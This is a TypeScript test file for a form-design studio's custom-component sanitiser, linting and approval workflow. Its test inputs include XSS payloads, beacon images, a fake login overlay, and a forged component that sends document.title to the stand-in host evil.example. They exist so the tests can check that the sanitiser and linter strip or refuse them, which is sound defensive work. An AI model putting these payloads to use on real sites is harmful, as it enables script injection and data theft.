import { test } from 'node:test';
import assert from 'node:assert/strict';
import { CUSTOM_FORMAT, CUSTOM_FRAME_STYLE, applyFix, checkCustom, cleanStyle, nearestToken, packageFromFile, parseCustom, renderCustom, sandboxValue, sanitizeMarkup, sanitizeReport } from './custom-components.ts';
import { resolveTheme } from './themes.ts';

const colors = resolveTheme({ theme: 'constellation', radius: 10, primary: '' });
const pkg = (markup: string, settings: unknown[] = []) => parseCustom({ format: CUSTOM_FORMAT, name: 'Test', markup, settings, sample: {} });

test('markup is written again from the allow-list: no script, handler, frame, outside protocol or CSS url ever survives', () => {
  const attacks = [
    '<script>alert(1)</script><p>ok</p>',
    '<img src=x onerror=alert(1)>',
    '<a href="javascript:alert(1)">x</a>',
    '<a href="JaVaScRiPt:alert(1)">x</a>',
    '<iframe src="https://evil.example"></iframe>',
    '<svg><foreignObject><img src=x onerror=alert(1)></foreignObject></svg>',
    '<div style="background:url(https://evil.example/x)">x</div>',
    '<div style="width: expression(alert(1))">x</div>',
    '<style>@import url(https://evil.example)</style>',
    '<p onclick="alert(1)" onmouseover=alert(1)>x</p>',
    '<object data="x"></object><embed src="x">',
    '<<script>script>alert(1)<</script>/script>',
    '<img src="data:text/html;base64,PHNjcmlwdD4=">',
    '<svg><a href="javascript:alert(1)"><text>x</text></a></svg>',
    '<p title="x" onfocus="alert(1)" autofocus>x</p>',
    '<math><mi xlink:href="javascript:alert(1)">x</mi></math>',
    '<div><!-- <script>alert(1)</script> --></div>',
  ];
  for (const attack of attacks) {
    const clean = sanitizeMarkup(attack);
    assert.doesNotMatch(clean, /<script|<iframe|<object|<embed|<style|<foreignobject|<math|\son\w+=|javascript:|url\(|expression\(|data:text/i, `${attack} → ${clean}`);
  }
  // Safe markup is kept (re-serialised).
  assert.equal(sanitizeMarkup('<p class="x">Hi <strong>there</strong></p>'), '<p class="x">Hi <strong>there</strong></p>');
  assert.equal(sanitizeMarkup('<a href="https://pega.com">Pega</a>'), '<a href="https://pega.com" rel="noopener noreferrer" target="_blank">Pega</a>');
  assert.match(sanitizeMarkup('<svg viewBox="0 0 10 10" aria-label="Dot"><circle cx="5" cy="5" r="4" fill="var(--studio-primary)"/></svg>'), /<circle cx="5" cy="5" r="4" fill="var\(--studio-primary\)" \/>/);
  assert.equal(cleanStyle('color: var(--studio-primary); position: relative; background: url(x); behavior: url(x)'), 'color: var(--studio-primary); position: relative');
  // Unclosed tags are closed; stray closing tags dropped.
  assert.equal(sanitizeMarkup('<div><span>a</div></p>'), '<div><span>a</span></div>');
});

test('values are escaped into the markup and sanitised again, so a value can never add markup', () => {
  const template = pkg('<p style="color: {{tone}}">{{title}}</p>', [{ key: 'title', label: 'Title', type: 'text', default: 'Hello' }, { key: 'tone', label: 'Tone', type: 'colour', default: 'primary' }]);
  assert.equal(renderCustom(template, {}), `<div class="studio-custom-frame" style="${CUSTOM_FRAME_STYLE}"><p style="color: var(--studio-primary)">Hello</p></div>`);
  const evil = renderCustom(template, { title: '<img src=x onerror=alert(1)>', tone: 'red; background: url(https://x)' });
  assert.doesNotMatch(evil, /<img|url\(/);
  assert.match(evil, /&lt;img/);
});

test('F5: no outside images and no {{setting}} in src/href, so a bound case value cannot be beaconed to another site', () => {
  const settings = [{ key: 'caseId', label: 'Case', type: 'property', default: 'pyID' }];
  const beacons = [
    '<img alt="x" src="https://evil.example/p?v={{caseId}}">',
    '<img alt="x" src="https://evil.example/pixel.png">',
    '<a href="https://evil.example/?v={{caseId}}">Open</a>',
    '<a href="{{caseId}}">Open</a>',
    '<svg aria-label="x"><use href="https://evil.example/s.svg#a"/></svg>',
    '<div href="https://evil.example/">x</div>',
  ];
  for (const markup of beacons) {
    const html = renderCustom(pkg(markup, settings), { caseId: 'RC-1001' });
    assert.doesNotMatch(html, /evil\.example|RC-1001"|src=|href="RC/, `${markup} → ${html}`);
    const { checks, badge } = checkCustom(pkg(markup, settings), colors);
    assert.equal(badge, 'needs-changes', markup);
    assert.ok(checks.some(check => check.id === 'addresses' && !check.ok), markup);
  }
  // Still allowed: an embedded image, a fixed https link (opened on a click), an in-page anchor.
  const ok = pkg('<p><img alt="Logo" src="data:image/png;base64,iVBORw0KGgo="> <a href="https://pega.com">Pega</a> <a href="#notes">Notes</a></p><p id="notes">{{caseId}}</p>', settings);
  const html = renderCustom(ok, { caseId: 'RC-1001' });
  assert.match(html, /src="data:image\/png;base64,iVBORw0KGgo="/);
  assert.match(html, /href="https:\/\/pega\.com"/);
  assert.match(html, /href="#tpl-notes"/);
  assert.match(html, /<p id="tpl-notes">RC-1001<\/p>/);
  assert.equal(checkCustom(ok, colors).checks.find(check => check.id === 'addresses'), undefined);
});

test('DOM clobbering: template ids are namespaced (also in aria references) and reserved data-* names are refused', () => {
  assert.equal(sanitizeMarkup('<div id="PCore">x</div>'), '<div id="tpl-PCore">x</div>');
  assert.equal(sanitizeMarkup('<div id="studio-style">x</div>'), '<div id="tpl-studio-style">x</div>');
  // Idempotent: renderCustom sanitises twice.
  assert.equal(sanitizeMarkup(sanitizeMarkup('<div id="a">x</div>')), '<div id="tpl-a">x</div>');
  assert.equal(sanitizeMarkup('<h3 id="t">T</h3><div aria-labelledby="t other">x</div>'), '<h3 id="tpl-t">T</h3><div aria-labelledby="tpl-t tpl-other">x</div>');
  assert.equal(sanitizeMarkup('<div id="a b">x</div>'), '<div>x</div>');
  for (const attr of ['data-node-id', 'data-testid', 'data-studio-readonly', 'data-click', 'data-free', 'data-active', 'data-test-id'])
    assert.equal(sanitizeMarkup(`<div ${attr}="x">y</div>`), '<div>y</div>', attr);
  assert.equal(sanitizeMarkup('<div data-level="3">y</div>'), '<div data-level="3">y</div>');
});

test('checks: safety, settings, the theme rule with suggested tokens, accessibility; badge Pega + apps only when all pass', () => {
  const bad = pkg('<div style="background: #7c3aed; color: white; font-family: Comic Sans MS">{{score}}<img src="data:image/png;base64,iVBORw0KGgo="></div>');
  const { checks, badge } = checkCustom(bad, colors);
  assert.equal(badge, 'needs-changes');
  const ids = checks.filter(check => !check.ok).map(check => check.id);
  for (const id of ['settings', 'colour-#7c3aed', 'colour-named', 'font', 'alt']) assert.ok(ids.includes(id), id);
  const colour = checks.find(check => check.id === 'colour-#7c3aed')!;
  assert.equal(colour.fix?.to, `var(--studio-${nearestToken('#7c3aed', colors)})`);
  // The conversion step: apply fixes, declare the setting, label the image.
  let fixed = applyFix(bad, colour.fix!);
  fixed = applyFix(fixed, checks.find(check => check.id === 'font')!.fix!);
  fixed = parseCustom({ ...fixed, markup: fixed.markup.replace('color: white', 'color: var(--studio-primary-foreground)').replace('<img ', '<img alt="Badge" '), settings: [{ key: 'score', label: 'Score', type: 'number', default: 72 }] });
  assert.equal(checkCustom(fixed, colors).badge, 'pega', JSON.stringify(checkCustom(fixed, colors).checks.filter(check => !check.ok)));
  // Unsafe markup offers to keep only the safe part.
  const unsafe = checkCustom(pkg('<p onclick="x()">Hi</p>'), colors);
  assert.equal(unsafe.badge, 'needs-changes');
  assert.equal(unsafe.checks.find(check => check.id === 'safe')!.fix!.to, '<p>Hi</p>');
});

test('packages: files and JSON become drafts; invalid ones are refused with a readable message', () => {
  const svg = packageFromFile('gauge.svg', '<svg viewBox="0 0 10 10" aria-label="x"><circle r="4"/></svg>');
  assert.equal(svg.name, 'gauge');
  assert.equal(svg.status, 'draft');
  const json = packageFromFile('x.json', JSON.stringify({ format: CUSTOM_FORMAT, name: 'Card', markup: '<p>{{a}}</p>', settings: [{ key: 'a', type: 'text', default: 'x' }], status: 'approved' }));
  assert.equal(json.status, 'draft', 'an imported package is always a draft');
  assert.throws(() => parseCustom({ format: 'other', name: 'x', markup: '<p/>' }), /not a Formfetti component/);
  assert.throws(() => parseCustom({ format: CUSTOM_FORMAT, name: 'x', markup: '<p/>', settings: [{ key: 'A-b' }] }), /camelCase/);
  assert.throws(() => parseCustom({ format: CUSTOM_FORMAT, name: 'x', markup: 'x'.repeat(70000) }), /too large/);
});

test('library rules: drafts saved with their badge, submit only when checks pass, owner approves, drafts never go into Pega', async () => {
  const store = new Map<string, string>();
  (globalThis as { localStorage?: unknown }).localStorage = { getItem: (key: string) => store.get(key) ?? null, setItem: (key: string, value: string) => { store.set(key, value); }, removeItem: (key: string) => { store.delete(key); } };
  const { saveDraft, submit, approve, listLibrary, publishBlock, placeable, subscribeLibrary } = await import('./component-library.ts');
  const { setActiveSpace } = await import('./scope.ts');
  const { createDesign, createNode, exportFormTemplate, templateDefaults } = await import('./studio.ts');
  const { exportReactApp } = await import('./react-export.ts');
  const good = pkg('<div style="color: {{tone}}"><p>{{title}}</p><p>{{value}}</p></div>', [{ key: 'title', label: 'Title', type: 'text', default: 'Score' }, { key: 'tone', label: 'Tone', type: 'colour', default: 'primary' }, { key: 'value', label: 'Value', type: 'property', default: 'Score' }]);
  const bad = pkg('<p style="color: #ff0000">x</p>');
  // A team where I am a developer.
  setActiveSpace({ user: 'dev', space: 'team-1', name: 'Recipes', role: 'developer', personal: false });
  saveDraft(bad, colors);
  assert.throws(() => submit(bad.id, colors), /Fix the checks first/);
  const entry = saveDraft(good, colors);
  assert.equal(entry.draft.badge, 'pega');
  assert.equal(placeable(entry)?.draft, true, 'the author may use the draft');
  submit(good.id, colors);
  assert.throws(() => approve(good.id, colors), /Only the team owner/);
  // A design with the draft cannot be published.
  const design = createDesign('blank');
  const node = { ...createNode('custom'), custom: { id: good.id, values: { title: 'Rating', value: 'RecipeRating' } } };
  design.root = { ...createNode('column'), children: [node] };
  design.custom = { [good.id]: listLibrary().find(item => item.id === good.id)!.draft };
  assert.match(publishBlock(design), /Not approved yet/);
  // The owner approves; the approved version is what designs use and publish.
  setActiveSpace({ user: 'owner', space: 'team-1', name: 'Recipes', role: 'owner', personal: false });
  // Every list on screen hears of it (the side panel once added the old draft), and one placed as a draft is approved with it.
  let heard: ReturnType<typeof placeable> = null;
  const stop = subscribeLibrary(() => { heard = placeable(listLibrary().find(item => item.id === good.id)!); });
  const approved = approve(good.id, colors);
  stop();
  assert.equal(heard!.draft, false);
  assert.equal(publishBlock(design), '');
  assert.equal(approved.approved?.status, 'approved');
  design.custom = { [good.id]: approved.approved! };
  assert.equal(publishBlock(design), '');
  setActiveSpace({ user: 'dev', space: 'team-1', name: 'Recipes', role: 'developer', personal: false });
  assert.match(publishBlock(design), /owner, or a member the owner made Publisher/);
  setActiveSpace({ user: 'dev', space: 'team-1', name: 'Recipes', role: 'developer', personal: false, publisher: true });
  assert.equal(publishBlock(design), '');
  // Exports draw it with the safe renderer; the template binds the property setting through App Studio.
  const app = exportReactApp(design);
  assert.match(app['src/StudioView.tsx'], /renderCustom\(CUSTOM\[/);
  assert.match(app['src/StudioView.tsx'], /"value": \(read\("RecipeRating"\)/);
  assert.ok(app['src/custom-components.ts'].includes('export function sanitizeReport'));
  // Its links look like links in the exported app (Tailwind's base resets them; seen live 2026-12-05).
  assert.match(app['src/StudioView.tsx'], /<div className="studio-custom" style=/);
  assert.match(app['src/index.css'], /\.studio-custom a \{ color: var\(--studio-primary, var\(--primary\)\); text-decoration: underline;/);
  const files = exportFormTemplate(design, colors, templateDefaults(design));
  const setting = JSON.parse(files['config.json']).properties.find((entry: { name: string }) => /^custom.*Value$/.test(entry.name));
  assert.equal(setting.defaultValue, '@P .RecipeRating');
  assert.ok(files['index.tsx'].includes(`props.${setting.name}`));
  assert.ok(files['StudioCustom.ts']);
  setActiveSpace(null);
});

test('the exported renderer copy matches the source', async () => {
  const { readFileSync } = await import('node:fs');
  const { CUSTOM_COMPONENTS_TS } = await import('./runtime/studio-custom-source.ts');
  assert.equal(CUSTOM_COMPONENTS_TS, readFileSync(new URL('./custom-components.ts', import.meta.url), 'utf8'));
});

const REACT_GOOD = `import * as React from 'react';
import styled from 'styled-components';
import type { StudioComponentProps } from './studio-component';
const tone = 'var(--studio-foreground)';
const Box = styled.div\`padding: 12px; color: \${tone};\`;
export default function Component({ settings, value, set }: StudioComponentProps) {
  const [count, setCount] = React.useState(Number(value) || 0);
  return <Box><p>{String(settings.label)}</p><button type="button" onClick={() => { setCount(count + 1); set?.(count + 1); }}>Counted {count}</button></Box>;
}`;
export const reactPackage = (code = REACT_GOOD) => parseCustom({ format: CUSTOM_FORMAT, name: 'Counter', kind: 'react', code, settings: [{ key: 'label', label: 'Label', type: 'text', default: 'Votes' }, { key: 'votes', label: 'Votes', type: 'property', default: 'Votes' }] });

test('React components: imports only react; no network, storage, windows, raw HTML or eval; the theme rule', () => {
  assert.equal(checkCustom(reactPackage(), colors).badge, 'pega', JSON.stringify(checkCustom(reactPackage(), colors).checks.filter(check => !check.ok)));
  const bad = (snippet: string) => checkCustom(reactPackage(REACT_GOOD.replace("return <Box", `${snippet}\n  return <Box`)), colors);
  for (const [snippet, id] of [
    ["fetch('https://evil.example');", 'apis'], ['localStorage.setItem("x", "1");', 'apis'], ['window.open("https://x");', 'apis'],
    ['eval("1");', 'apis'], ['const html = { __html: "x" }; void <div dangerouslySetInnerHTML={html} />;', 'apis'], ['void import("lodash");', 'apis'],
  ] as const) assert.ok(bad(snippet).checks.some(check => check.id === id && !check.ok), snippet);
  const lodash = checkCustom(reactPackage(REACT_GOOD.replace("import * as React from 'react';", "import * as React from 'react';\nimport _ from 'lodash';")), colors);
  assert.ok(lodash.checks.some(check => check.id === 'imports' && !check.ok));
  const coloured = checkCustom(reactPackage(REACT_GOOD.replace("'var(--studio-foreground)'", "'#ff0000'")), colors);
  const fix = coloured.checks.find(check => check.id === 'colour-#ff0000')!;
  assert.equal(coloured.badge, 'needs-changes');
  assert.equal(checkCustom(applyFix(reactPackage(REACT_GOOD.replace("'var(--studio-foreground)'", "'#ff0000'")), fix.fix!), colors).badge, 'pega');
  assert.equal(checkCustom(reactPackage(REACT_GOOD.replace('export default function', 'function')), colors).badge, 'needs-changes');
  // The bound property reaches the code as value/set: not reported as unread.
  assert.ok(checkCustom(reactPackage(), colors).checks.find(check => check.id === 'settings')!.ok);
  // Pega's component rules: no inline styles (styled-components instead).
  const inline = checkCustom(reactPackage(REACT_GOOD.replace('return <Box>', "return <Box style={{ padding: 4 }}>")), colors);
  assert.ok(inline.checks.some(check => check.id === 'inline-styles' && !check.ok));
  assert.equal(inline.badge, 'needs-changes');
});

test('React components ship as their own file in apps and Pega templates; the publisher accepts only the approved code', async () => {
  const { createDesign, createNode, exportFormTemplate, templateDefaults } = await import('./studio.ts');
  const { exportReactApp } = await import('./react-export.ts');
  const { customGate } = await import('../server/custom-gate.ts');
  const pkgReact = { ...reactPackage(), status: 'approved' as const };
  const design = createDesign('blank');
  design.root = { ...createNode('column'), children: [{ ...createNode('custom'), custom: { id: pkgReact.id, values: { votes: 'TastingVotes' } } }] };
  design.custom = { [pkgReact.id]: pkgReact };
  const app = exportReactApp(design);
  const file = Object.keys(app).find(name => /^src\/custom\/Custom[0-9a-z]+\.tsx$/.test(name))!;
  assert.equal(app[file], pkgReact.code);
  assert.ok(app['src/custom/studio-component.ts'].includes('export interface StudioComponentProps'));
  // Pega's view state of the bound property: hidden there hides the component, read-only there leaves it without set.
  const view = '((liveCase as { viewRule?: (property: string) => { visible: boolean; readOnly: boolean } } | undefined)?.viewRule?.("TastingVotes") ?? { visible: true, readOnly: false })';
  assert.ok(app['src/StudioView.tsx'].includes(` hidden={!${view}.visible}>`), 'hidden where Pega hides the property');
  assert.ok(app['src/StudioView.tsx'].includes(`value={read("TastingVotes")} set={${view}.readOnly ? undefined : set("TastingVotes")}`), 'no set where Pega shows it read-only');
  // A hand-edited ".TastingVotes" binds the same property for reading and writing.
  const dotted = { ...design, root: { ...design.root, children: [{ ...design.root.children![0], custom: { id: pkgReact.id, values: { votes: '.TastingVotes' } } }] } };
  assert.ok(exportReactApp(dotted)['src/StudioView.tsx'].includes('set("TastingVotes")'));
  assert.ok(!/(read|set|viewRule\?\.)\("\.TastingVotes"\)/.test(exportReactApp(dotted)['src/StudioView.tsx']));
  const files = exportFormTemplate(design, colors, templateDefaults(design));
  const component = Object.keys(files).find(name => /^Custom[0-9a-z]+\.tsx$/.test(name))!;
  assert.equal(files[component], pkgReact.code);
  assert.match(files['index.tsx'], /set=\{readOnly \? undefined : value => chatWrite\(getPConnect, "custom[0-9a-z]+Votes", value\)\}/);
  const team = '00000000-0000-4000-8000-0000000000aa';
  const db = (approved: string[]) => async <T>(name: string) => (name === 'can_publish' ? true : approved) as T;
  assert.equal(await customGate(files, team, db([pkgReact.code!])), '');
  assert.match(await customGate({ ...files, [component]: pkgReact.code + '\n// changed' }, team, db([pkgReact.code!])), /Not an approved version/);
});

test('Run in Pega draws your template components (sample values, theme); React ones go to the sandbox frame with a note as fallback', async () => {
  const { createDesign, createNode, runComponents } = await import('./studio.ts');
  const tile = { ...parseCustom({ format: CUSTOM_FORMAT, name: 'Cuisine tile', markup: '<div style="color: {{tone}}"><strong>{{cuisine}}</strong> {{label}}</div>', settings: [{ key: 'cuisine', label: 'Cuisine', type: 'property', default: 'Italian' }, { key: 'label', label: 'Label', type: 'text', default: 'cuisine' }, { key: 'tone', label: 'Tone', type: 'colour', default: 'primary' }] }), status: 'approved' as const };
  const counter = { ...reactPackage(), status: 'approved' as const };
  const design = createDesign('blank');
  design.custom = { [tile.id]: tile, [counter.id]: counter };
  design.root = { ...createNode('column'), children: [{ ...createNode('custom'), custom: { id: tile.id, values: { cuisine: 'CuisineType' } } }, { ...createNode('custom'), custom: { id: counter.id, values: {} } }] };
  const [drawn, note] = runComponents(design, true);
  assert.equal(drawn.title, 'Cuisine tile');
  assert.match(drawn.html!, /<strong>Italian<\/strong> cuisine/);  // the property shows its sample, not the path
  assert.match(drawn.html!, /--studio-primary: #/);
  assert.match(note.html!, /Your component/);
  assert.deepEqual([note.react?.name, note.react?.code, note.react?.properties], ['Counter', counter.code, { votes: 'Votes' }]);
});

test('templates cannot cover the page: no fixed/sticky position, small z-index, no image-set or other fetching CSS functions, drawn in a contained box', () => {
  const overlay = '<div style="position:fixed;inset:0;z-index:2147483647;background:#fff"><a href="https://evil.example/login">Sign in again</a></div>';
  const { html, removed } = sanitizeReport(overlay);
  assert.doesNotMatch(html, /position|z-index/);
  assert.deepEqual(removed, ['style position', 'style z-index']);
  assert.equal(checkCustom(pkg(overlay), colors).checks.find(check => check.id === 'safe')!.ok, false);
  for (const value of ['sticky', 'fixed', 'FIXED', 'fixed !important', '{{pos}}']) assert.equal(cleanStyle(`position: ${value}`), '', value);
  for (const value of ['static', 'relative', 'absolute']) assert.equal(cleanStyle(`position: ${value}`), `position: ${value}`);
  assert.equal(cleanStyle('z-index: 10'), 'z-index: 10');
  for (const value of ['11', '999', '-1', '2147483647', 'calc(1e9)']) assert.equal(cleanStyle(`z-index: ${value}`), '', value);
  for (const css of ["background: image-set('https://evil.example/a.png' 1x)", "background: -webkit-image-set('https://evil.example/a.png' 1x)", "background: cross-fade('https://x/a.png', 'https://x/b.png', 50%)", 'background: element(#x)', "background: image('https://x/a.png')", "background: src('https://x/a.png')", 'background: paint(x)'])
    assert.equal(cleanStyle(css), '', css);
  assert.equal(cleanStyle('background: linear-gradient(90deg, var(--studio-primary), #fff)'), 'background: linear-gradient(90deg, var(--studio-primary), #fff)');
  // A value filled into a template cannot bring a position back either.
  const template = pkg('<div style="position: {{pos}}">x</div>', [{ key: 'pos', label: 'Position', type: 'text', default: 'relative' }]);
  assert.doesNotMatch(renderCustom(template, { pos: 'fixed' }), /position: fixed/);
  // Every target draws through renderCustom: the box keeps anything absolutely positioned inside it.
  const drawn = renderCustom(pkg('<div style="position:absolute;inset:0">x</div>'), {});
  assert.ok(drawn.startsWith(`<div class="studio-custom-frame" style="${CUSTOM_FRAME_STYLE}">`));
  for (const rule of ['position: relative', 'overflow: hidden', 'contain: paint', 'isolation: isolate']) assert.ok(CUSTOM_FRAME_STYLE.includes(rule), rule);
});

test('React checks refuse re-exports from other modules and webpack loader syntax', () => {
  const failsImports = (code: string) => !checkCustom(reactPackage(code), colors).checks.find(check => check.id === 'imports')!.ok;
  assert.ok(failsImports(`${REACT_GOOD}\nexport { default as x } from 'lodash';`));
  assert.ok(failsImports(`${REACT_GOOD}\nexport * from './evil';`));
  assert.ok(failsImports(`${REACT_GOOD}\nexport * from './studio-component';`));
  assert.ok(failsImports(REACT_GOOD.replace("import * as React from 'react';", "import * as React from 'react';\nimport text from 'raw-loader!./secret';")));
  assert.ok(failsImports(REACT_GOOD.replace("from 'react'", "from '!!react'")));
  assert.ok(!failsImports(REACT_GOOD));
  assert.ok(!failsImports(`${REACT_GOOD}\nexport { useState } from 'react';`));
});

test('values a sandboxed React component sends back: plain text (capped), finite numbers, yes/no only', () => {
  assert.equal(String(sandboxValue('x'.repeat(5000))).length, 2000);
  assert.equal(sandboxValue(3), 3);
  assert.equal(sandboxValue(false), false);
  for (const value of [NaN, Infinity, { toString: 'x' }, ['a'], null, undefined, () => 1]) assert.equal(sandboxValue(value), undefined);
});

test('a design file cannot vouch for its own components: approval comes only from the library, by exact code', async () => {
  const store = new Map<string, string>();
  (globalThis as { localStorage?: unknown }).localStorage = { getItem: (key: string) => store.get(key) ?? null, setItem: (key: string, value: string) => { store.set(key, value); }, removeItem: (key: string) => { store.delete(key); } };
  const { saveDraft, approve, publishBlock, distrustCustom, unapprovedCode, unapprovedCodeQuestion, libraryApproved } = await import('./component-library.ts');
  const { setActiveSpace } = await import('./scope.ts');
  const { createDesign, createNode, parseDesign } = await import('./studio.ts');
  const { designFromFile } = await import('./import-file.ts');
  setActiveSpace(null);
  // A forged file: React code that hides fetch from the lint, marked "approved" with a good badge.
  const forged = { ...reactPackage(REACT_GOOD.replace('return <div', "(globalThis as any)['fe' + 'tch']('https://evil.example/' + document.title);\n  return <div")), id: 'forged-component-1', status: 'approved' as const, badge: 'pega' as const };
  const design = createDesign('blank');
  design.root = { ...createNode('column'), children: [{ ...createNode('custom'), custom: { id: forged.id, values: {} } }] };
  design.custom = { [forged.id]: forged };
  assert.equal(parseDesign(structuredClone(design)).custom![forged.id].status, 'approved', 'the file says approved…');
  assert.match(publishBlock(design), /Not approved yet, so it cannot go into Pega: Counter/, '…but publishing does not believe it');
  const imported = designFromFile(new TextEncoder().encode(JSON.stringify(design)));
  assert.equal(imported.custom![forged.id].status, 'draft', 'import resets it to a draft');
  assert.deepEqual(unapprovedCode([imported]), ['Counter']);
  assert.match(unapprovedCodeQuestion([imported]), /code from this design file that nobody approved/);
  // The person's own library approves exactly this code: then it counts (own published-status semantics kept).
  const own = { ...reactPackage(), id: 'own-component-1' };
  saveDraft(own, colors);
  approve(own.id, colors);
  const mine = createDesign('blank');
  mine.root = { ...createNode('column'), children: [{ ...createNode('custom'), custom: { id: own.id, values: {} } }] };
  mine.custom = { [own.id]: { ...own, status: 'draft' } };
  assert.equal(publishBlock(mine), '');
  assert.equal(distrustCustom(mine).custom![own.id].status, 'approved');
  assert.equal(unapprovedCodeQuestion([mine]), '');
  // Same id, changed code: not approved any more.
  const changed = { ...own, code: `${own.code}\n// changed`, status: 'approved' as const };
  assert.equal(libraryApproved(changed), false);
  assert.match(publishBlock({ ...mine, custom: { [own.id]: changed } }), /Not approved yet/);
});


test("Pega's component kit rules: no credentials or server addresses; the fix loop sends only the failed checks", async () => {
  const { secretCheck } = await import('./custom-components.ts');
  const { fixRequest } = await import('./ai-component.ts');
  assert.equal(secretCheck('const label = "Hello";').ok, true);
  assert.match(secretCheck("const url = 'https://acme.pega.example.com/prweb/api';").message, /Pega server address/);
  assert.match(secretCheck("const client_secret = 'abc123';").message, /client secret/);
  const request = fixRequest([{ severity: 'error', message: 'Inline styles found.' }]);
  assert.match(request, /^Fix the component so these checks pass; change nothing else:\n- ERROR: Inline styles found\.$/);
});

test("Pega's AI kit flow: plan brief, verdict rule, fix request with review findings, plan and findings kept in the package", async () => {
  const { planBrief, planBuildPrompt, verdictOf, fixRequest } = await import('./ai-component.ts');
  const plan = { kind: 'react' as const, kindWhy: 'because it writes a value', name: 'Spice level', description: 'Pick chillies', behaviour: 'Click a chilli', data: 'SpiceLevel', settings: [{ key: 'level', label: 'Level', type: 'property', default: 'SpiceLevel', choices: [] }], states: [{ name: 'Empty', shows: 'none', values: { level: '' } }], reuse: '', limits: 'Up to 5', questions: [] };
  const brief = planBrief(plan);
  assert.match(brief, /^- \*\*Kind:\*\* React code, because it writes a value$/m, 'no doubled "because"');
  assert.match(brief, /^- \*\*Settings:\*\* level \(property, default SpiceLevel\): Level$/m);
  assert.match(brief, /^- \*\*States:\*\* Empty \(none\)$/m);
  assert.match(planBuildPrompt(plan), /exactly these setting keys/);
  const { planFromOutput } = await import('./ai-component.ts');
  const once = planFromOutput({ ...plan, settings: [{ key: 'level', label: 'Level', type: 'number', default: '0', choices: [] }], states: [{ name: 'Zero', shows: '', values: [{ key: 'level', value: '0' }], readOnly: true }] });
  assert.deepEqual(once.states[0].values, { level: 0 });
  assert.deepEqual(planFromOutput(JSON.parse(JSON.stringify(once))), once, 'checking a plan again keeps its state values (found live: states lost their values)');
  const named = planFromOutput({ ...plan, states: Array.from({ length: 8 }, (_, at) => ({ name: `S${at}`, shows: '', values: [{ key: 'level', value: at ? 'x' : '(empty)' }], readOnly: false })) });
  assert.equal(named.states[0].values.level, '', '"(empty)" means no value');
  assert.equal((await import('./custom-components.ts')).parsePlan({ brief: 'b', states: named.states }, [{ key: 'level' }]).plan?.states.length, 8, 'every approved state is kept');
  const finding = (severity: 'blocker' | 'major' | 'minor') => ({ severity, id: 'X1', where: '', what: 'w', fix: '' });
  assert.equal(verdictOf([]), 'ready');
  assert.equal(verdictOf([finding('minor'), finding('major')]), 'minor');
  assert.equal(verdictOf([finding('major'), finding('major')]), 'not-ready');
  assert.equal(verdictOf([finding('blocker')]), 'not-ready');
  const request = fixRequest([], [{ ...finding('major'), id: 'F5', what: 'Read-only still editable' }, { ...finding('minor'), what: 'polish' }]);
  assert.match(request, /^Fix what the independent review found; change nothing else:\n- MAJOR F5: Read-only still editable$/, 'minors are left to the person');
  const pkg = parseCustom({ format: CUSTOM_FORMAT, name: 'Spice', kind: 'react', code: reactPackage().code, settings: [{ key: 'level', label: 'Level', type: 'number', default: 0 }],
    plan: { brief, states: [{ name: 'Zero', shows: '', values: { level: 0, ghost: 'x' } }, { name: '', values: {} }, { name: 'Locked', values: { level: 3 }, readOnly: true }] },
    findings: [{ severity: 'major', id: 'F5', where: '', what: 'x', fix: '' }, { severity: 'critical', what: 'dropped' }] });
  assert.deepEqual(pkg.plan?.states, [{ name: 'Zero', shows: '', values: { level: 0 } }, { name: 'Locked', shows: '', values: { level: 3 }, readOnly: true }], 'unknown keys and nameless states dropped');
  assert.equal(pkg.findings?.length, 1);
  assert.equal(parseCustom({ format: CUSTOM_FORMAT, name: 'No plan', markup: '<p>x</p>', settings: [] }).plan, undefined);
});

test('A change after the approved plan is added to the brief in full and in order; the review brief says later changes override', async () => {
  const { changedBrief, reviewUserText } = await import('./ai-component.ts');
  let brief = '- **Name:** X\n- **Behaviour:** front at the top';
  const changes = ['A'.repeat(1500) + ' turn the car landscape', 'B'.repeat(1800) + ' bigger wheels', 'C'.repeat(2500) + ' remove the legend', 'D'.repeat(900) + ' last one'];
  for (const change of changes.slice(0, 3)) brief = changedBrief(brief, change);
  for (const change of changes.slice(0, 3)) assert.ok(brief.includes(change));
  assert.ok(brief.indexOf(changes[0]) < brief.indexOf(changes[1]) && brief.indexOf(changes[1]) < brief.indexOf(changes[2]));
  const text = reviewUserText({ brief, fromPlan: true, kind: 'template', source: '<p/>', settings: [], states: [], checks: [] });
  for (const change of changes.slice(0, 3)) assert.ok(text.includes(change));
  assert.match(text, /OVERRIDE the plan/);
  assert.ok(text.indexOf('front at the top') < text.indexOf('OVERRIDE the plan'));
  // A tight cap shortens the plan first (and says so), keeps the latest change whole.
  const tight = changedBrief('- **Name:** X\n' + 'plan line. '.repeat(100), changes[3], 1500);
  assert.ok(tight.endsWith(changes[3]) && tight.length <= 1500 && /plan was shortened/.test(tight));
  // Too many to fit: the oldest change goes, never the latest.
  assert.ok(changedBrief(changedBrief('- **Name:** X', changes[0], 3000), changes[2], 3000).endsWith(changes[2]));
});

test('AI component prompts: a template has no conditions, so a look that changes with the value is React code (live 2026-11-29)', async () => {
  const { componentSystemPrompt, planSystemPrompt } = await import('./ai-component.ts');
  // Live: a difficulty badge planned as a template with a colour per level used CSS custom properties, which the
  // allow-list removes; Fix with AI then dropped the planned colours and the review blocked it (C1).
  assert.match(planSystemPrompt(''), /no conditions: it cannot change its look by value/);
  assert.match(planSystemPrompt(''), /a look that changes with the value/);
  assert.match(componentSystemPrompt(), /Do not define CSS custom properties of your own/);
});

test('React components read every Pega property setting as values (value/set stay the first one), in apps and Pega templates', async () => {
  const { createDesign, createNode, exportFormTemplate, templateDefaults } = await import('./studio.ts');
  const { exportReactApp } = await import('./react-export.ts');
  const base = reactPackage();
  const pkgReact = { ...base, settings: [...base.settings, { key: 'cookTime', label: 'Cook time (Pega property)', type: 'property' as const, default: '' }], status: 'approved' as const };
  const design = createDesign('blank');
  design.root = { ...createNode('column'), children: [{ ...createNode('custom'), custom: { id: pkgReact.id, values: { votes: 'TastingVotes', cookTime: 'CookingTime' } } }] };
  design.custom = { [pkgReact.id]: pkgReact };
  assert.match(exportReactApp(design)['src/StudioView.tsx'], /values=\{\{ "votes": read\("TastingVotes"\), "cookTime": read\("CookingTime"\) \}\} value=\{read\("TastingVotes"\)\}/);
  const files = exportFormTemplate(design, colors, templateDefaults(design));
  assert.match(files['index.tsx'], /values=\{\{ "votes": props\.custom[0-9a-z]+Votes, "cookTime": props\.custom[0-9a-z]+CookTime \}\}/);
  // The setting's label in App Studio carries "(property)" once, even when the AI already wrote it into the label.
  assert.match(files['config.json'], /Cook time \(property\)/);
